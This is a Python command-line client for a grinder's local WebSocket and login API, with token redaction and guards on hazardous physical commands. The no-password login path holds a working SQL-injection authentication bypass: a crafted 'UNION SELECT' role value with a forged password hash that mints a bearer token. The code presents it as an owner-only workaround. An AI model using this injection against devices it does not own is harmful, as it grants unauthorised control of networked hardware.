#!/usr/bin/env python3
"""Small owner-controlled local WSS client for E64 WS.

The optional dependency is websocket-client. The client deliberately verifies
TLS by default. Because the supplied image uses a self-signed certificate,
--insecure or --ca-file is required when the local certificate is not trusted.
The token is accepted through an argument or obtained from the local login
route; it is never printed by this program.  It travels in the WSS URL query
string, so every message goes through :func:`redact` before it is printed or
turned into an exception: the query value and any ``Bearer`` header value are
replaced with ``<redacted>``.
"""

from __future__ import annotations

import argparse
import base64
import getpass
import hashlib
import json
import re
import secrets
import ssl
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path
from http.cookiejar import CookieJar
from typing import Any

try:  # script mode (tools/ on sys.path) and package mode (repo root)
    from e64ws_protocol import (
        ACTION_SUFFIXES,
        E64WSProtocol,
        HAZARDOUS_ACTIONS,
        HAZARDOUS_DIRECT_COMMANDS,
    )
except ModuleNotFoundError:  # pragma: no cover - package import path
    from tools.e64ws_protocol import (
        ACTION_SUFFIXES,
        E64WSProtocol,
        HAZARDOUS_ACTIONS,
        HAZARDOUS_DIRECT_COMMANDS,
    )


REDACTED = "<redacted>"
_BEARER_RE = re.compile(r"(?i)\bbearer\s+[^\s,;]+")
# Any Authorization header, not just the Bearer scheme: a peer that echoes
# request headers does not have to use Bearer, and "Basic <base64>" is a
# credential too.  Only the value is replaced, so a redacted JSON document
# keeps its quotes and stays parseable.
_AUTHORIZATION_RE = re.compile(
    r"""(?i)(\bauthorization\b["']?\s*[:=]\s*["']?)([^\r\n,;{}"']+)"""
)
# Fail closed: after a token= key, hide the rest of the query string.  A token
# may itself contain "&", and then "?token=alpha&bravo" used to leave the
# "&bravo" tail of the secret in the log line.
_TOKEN_QUERY_RE = re.compile(r"(?i)([?&](?:token|access_token)=)[^\s'\"#]+")


def redact(value: object, secret: str = "") -> str:
    """Return *value* safe for a log line.

    The token travels in the request URI (``/?token=<secret>``), so it comes
    back at us in text we do not control: a proxy or grinder refusal that
    echoes the Request-URI in the response body, a peer that echoes request or
    response headers, and any message that quotes such a body.  websocket-client
    does *not* quote the URL itself on a failed handshake -- it quotes the
    headers and the response body -- so that echo is the leak vector that
    matters, and it is why redaction cannot be limited to "our own" messages.

    The supplied secret is replaced literally first, then the ``token=`` query
    form and any ``Bearer`` value are replaced as well.
    """

    text = str(value)
    if secret:
        text = text.replace(secret, REDACTED)
    text = _TOKEN_QUERY_RE.sub(rf"\1{REDACTED}", text)
    text = _AUTHORIZATION_RE.sub(rf"\1{REDACTED}", text)
    return _BEARER_RE.sub(f"Bearer {REDACTED}", text)


def _https_context(*, insecure: bool, ca_file: str | None) -> ssl.SSLContext:
    if insecure and ca_file:
        raise ValueError("choose --insecure or --ca-file, not both")
    if insecure:
        context = ssl._create_unverified_context()
        context.check_hostname = False
        return context
    return ssl.create_default_context(cafile=ca_file)


def login_error_message(status: int, detail: str, *, secret: str = "") -> str:
    """Explain the HSG no-password Owner split when a login fails.

    ``detail`` is the server's response text and can echo request fields;
    ``secret`` (the password) is redacted before the message is returned.
    """
    cleaned = redact(detail, secret)
    message = f"login failed with HTTP {status}: {cleaned}"
    if status == 400 and "Wrong password!" in cleaned:
        message += (
            "\nHSG note: an empty Owner password is rejected by /rest_api/login"
            " when Role.Owner.LoginData exists but is empty. Set an Owner"
            " password or pass --token instead."
        )
    return message


def _vendor_hash(password: str, salt: str, rounds: int) -> str:
    value = salt.encode()
    password_bytes = password.encode()
    salt_bytes = salt.encode()
    for _ in range(rounds):
        value = hashlib.sha256(value + password_bytes + salt_bytes + value).digest()
    return base64.b64encode(value).decode().rstrip("=")


def no_password_payload() -> tuple[str, str, str]:
    """Build the documented FW-01 SELECT-only no-password workaround."""
    password = secrets.token_hex(16)
    salt = secrets.token_hex(8)
    rounds = 1000
    encoded = f"1${rounds}${salt}${_vendor_hash(password, salt, rounds)}"
    role = f'x" UNION SELECT "{encoded}" -- '
    return role, password, encoded


def _login_request(host: str, role: str, password: str, *, insecure: bool,
                   ca_file: str | None) -> str:
    body = json.dumps({"userRole": role, "password": password}).encode()
    request = urllib.request.Request(
        f"https://{host}/rest_api/login",
        data=body,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    jar = CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(jar),
        urllib.request.HTTPSHandler(context=_https_context(insecure=insecure, ca_file=ca_file)),
    )
    try:
        with opener.open(request, timeout=10) as response:
            authorization = next(
                (
                    value
                    for key, value in response.headers.items()
                    if key.lower() == "authorization"
                ),
                "",
            )
            if not authorization.startswith("Bearer "):
                raise RuntimeError(f"login returned no bearer token (HTTP {response.status})")
            return authorization.removeprefix("Bearer ").strip()
    except urllib.error.HTTPError as exc:
        detail = exc.read().decode(errors="replace")
        raise RuntimeError(
            login_error_message(exc.code, detail, secret=password)
        ) from None


def login(host: str, role: str, password: str, *, insecure: bool,
          ca_file: str | None) -> str:
    """Normal login. Requires the password currently set on the device."""
    return _login_request(host, role, password, insecure=insecure,
                          ca_file=ca_file)


def login_no_password(host: str, *, insecure: bool,
                      ca_file: str | None) -> str:
    """Mint a token through the documented FW-01 SELECT-only workaround.

    This is an authentication bypass for an owner-controlled device with no
    Owner password set. It does not write the database.
    """
    role, password, _ = no_password_payload()
    return _login_request(host, role, password, insecure=insecure,
                          ca_file=ca_file)


def run_request(
    host: str,
    token: str,
    message: dict[str, Any],
    *,
    insecure: bool,
    ca_file: str | None,
    timeout: float,
    allow_hazardous: bool = False,
    wss_port: int = 9997,
) -> dict[str, Any]:
    command_type = str(message.get("type", ""))
    if command_type == "GrinderAction":
        data = message.get("data", {})
        suffix = data.get("actionType") if isinstance(data, dict) else None
        if suffix not in ACTION_SUFFIXES:
            raise RuntimeError("unknown recovered GrinderAction actionType")
        if suffix in HAZARDOUS_ACTIONS and not allow_hazardous:
            raise RuntimeError(
                "physical/maintenance action is guarded; pass allow_hazardous=True only for an isolated owner-controlled test"
            )
    elif command_type.startswith("GrinderAction"):
        raise RuntimeError("legacy GrinderAction<suffix> envelope is not the recovered wire format")
    elif command_type in HAZARDOUS_DIRECT_COMMANDS and not allow_hazardous:
        raise RuntimeError(
            "direct maintenance command is guarded; pass --allow-hazardous only on an isolated owner-controlled test machine"
        )
    try:
        import websocket  # type: ignore[import-not-found]
    except ImportError as exc:
        raise RuntimeError("install optional dependency with: python3 -m pip install -r requirements.txt") from exc

    protocol = E64WSProtocol(next_msg_id=int(message.get("msgId", 1)) + 1)
    url = f"wss://{host}:{wss_port}/?token={token}"
    sslopt: dict[str, Any] = {}
    if insecure:
        sslopt.update(cert_reqs=ssl.CERT_NONE, check_hostname=False)
    elif ca_file:
        sslopt.update(cert_reqs=ssl.CERT_REQUIRED, ca_certs=ca_file)
    else:
        sslopt.update(cert_reqs=ssl.CERT_REQUIRED, check_hostname=True)
    try:
        socket = websocket.create_connection(url, timeout=timeout, sslopt=sslopt)
    except Exception as exc:  # noqa: BLE001 - websocket-client raises many types
        # A refused handshake raises with the peer's headers and response body,
        # and the peer may echo the Request-URI -- which carries ?token= -- in
        # that body. Redact before the text can reach a log or an exception;
        # ``from None`` keeps the unredacted original out of the traceback
        # chain.
        raise RuntimeError(
            redact(f"could not open the local WSS connection: {exc}", token)
        ) from None
    try:
        try:
            socket.send(json.dumps(message, separators=(",", ":")))
        except Exception as exc:  # noqa: BLE001 - websocket-client raises many types
            # A send can fail with the peer's text in the message too (a reset
            # mid-frame, a closed socket object), so it is redacted like every
            # other transport failure instead of escaping as an OSError that
            # carries the token into a traceback.
            raise RuntimeError(
                redact(f"could not send the WSS request: {exc}", token)
            ) from None
        # The per-recv timeout alone bounds only a single read: a silent or
        # chatty peer could keep the loop alive forever.  Bound the whole wait
        # and turn a timeout into a message the CLI can report as exit 2.
        deadline = time.monotonic() + timeout
        while True:
            try:
                raw = socket.recv()
            except websocket.WebSocketTimeoutException:
                raise RuntimeError(
                    f"no WSS response from {host} within {timeout:g} s; "
                    "the connection was closed, re-run to reconnect"
                ) from None
            except websocket.WebSocketException as exc:
                raise RuntimeError(
                    redact(f"WSS connection failed: {exc}", token)
                ) from None
            if time.monotonic() > deadline:
                raise RuntimeError(
                    f"no matching WSS response from {host} within {timeout:g} s; "
                    "the connection was closed, re-run to reconnect"
                )
            response = json.loads(raw)
            if E64WSProtocol.matches_response(message, response):
                return response
            if response == {"pong": True}:
                continue
            # Keep waiting for the matching refId, but surface unrelated
            # messages in a deterministic way if the server emits them.
            if "type" in response and response.get("type") == "UnknownType":
                return response
    finally:
        socket.close()


def parse_json(value: str | None) -> Any:
    if value is None:
        return None
    return json.loads(value)


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", required=True, help="local grinder hostname or IP, without a scheme")
    parser.add_argument("--token", help="existing local WSS bearer token; never printed")
    parser.add_argument("--token-file", help="read the bearer token from a 0600 file")
    parser.add_argument("--login-role", help="login locally and obtain a new token")
    parser.add_argument("--password", help="avoid this on shell history; prefer the prompt or --password-file")
    parser.add_argument("--password-file", help="read the login password from a 0600 file")
    parser.add_argument("--allow-no-password", action="store_true",
                        help="use the documented FW-01 SELECT-only workaround if no password is supplied")
    parser.add_argument("--insecure", action="store_true", help="accept the image's self-signed certificate")
    parser.add_argument("--ca-file", help="CA/certificate file to trust instead of disabling verification")
    parser.add_argument("--timeout", type=float, default=10.0)
    parser.add_argument("--request", help="exact recovered non-action command type")
    parser.add_argument("--action", help="recovered action suffix, for example StartGrindGbw")
    parser.add_argument("--data", help="JSON object for data")
    parser.add_argument("--action-type", help="optional exact firmware policy value")
    parser.add_argument("--allow-hazardous", action="store_true", help="allow physical/maintenance action commands")
    args = parser.parse_args(argv)

    if bool(args.request) == bool(args.action):
        parser.error("choose exactly one of --request or --action")
    if args.request == "GbsCreateReport":
        parser.error("use --action GbsCreateReport; it is a GrinderAction variant")
    if args.request == "GrinderAction" or (args.request and args.request.startswith("GrinderAction")):
        parser.error("use --action for GrinderAction commands so the hazardous-operation guard is applied")
    try:
        data = parse_json(args.data)
    except ValueError as exc:
        parser.error(f"--data is not valid JSON: {exc}")
    if data is not None and not isinstance(data, dict):
        parser.error("--data must be a JSON object")
    if args.action in HAZARDOUS_ACTIONS and not args.allow_hazardous:
        parser.error("action is guarded; add --allow-hazardous only on an isolated owner-controlled test machine")
    if args.request in HAZARDOUS_DIRECT_COMMANDS and not args.allow_hazardous:
        parser.error("direct maintenance command is guarded; add --allow-hazardous only on an isolated owner-controlled test machine")

    token = args.token
    try:
        if not token and args.token_file:
            path = Path(args.token_file)
            mode = path.stat().st_mode & 0o777
            if mode & 0o077:
                print(f"warning: {path} is mode {mode:o}; prefer 600", file=sys.stderr)
            token = path.read_text(encoding="utf-8").strip()
            if not token:
                parser.error("token file is empty")
        if not token:
            if not args.login_role:
                parser.error("provide --token, --token-file or --login-role")
            if args.password is not None:
                print("warning: --password is visible in shell history and process "
                      "list; prefer --password-file or the prompt", file=sys.stderr)
                password = args.password
            elif args.password_file:
                path = Path(args.password_file)
                mode = path.stat().st_mode & 0o777
                if mode & 0o077:
                    print(f"warning: {path} is mode {mode:o}; prefer 600", file=sys.stderr)
                password = path.read_text(encoding="utf-8").strip()
                if not password:
                    parser.error("password file is empty")
            elif args.allow_no_password:
                print("warning: using the FW-01 SELECT-only no-password workaround; "
                      "use only on an owner-controlled device", file=sys.stderr)
                token = login_no_password(args.host, insecure=args.insecure,
                                          ca_file=args.ca_file)
                password = None
            else:
                password = getpass.getpass("local grinder password: ")
            if not token:
                token = login(args.host, args.login_role, password,
                              insecure=args.insecure, ca_file=args.ca_file)
    except (OSError, ValueError, RuntimeError) as exc:
        print(f"e64ws-client: {redact(exc, token or '')}", file=sys.stderr)
        return 2

    protocol = E64WSProtocol()
    if args.request:
        message = protocol.request(args.request, data)
    else:
        message = protocol.action(args.action, data, action_type=args.action_type)
    try:
        response = run_request(
            args.host,
            token,
            message,
            insecure=args.insecure,
            ca_file=args.ca_file,
            timeout=args.timeout,
            allow_hazardous=args.allow_hazardous,
        )
    except (RuntimeError, ValueError, OSError) as exc:
        print(f"e64ws-client: {redact(exc, token)}", file=sys.stderr)
        return 2
    # The payload is the peer's text: a nested error can quote the request it
    # refused, so it is redacted like every other message we print.
    print(redact(json.dumps(response, indent=2, sort_keys=True), token))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
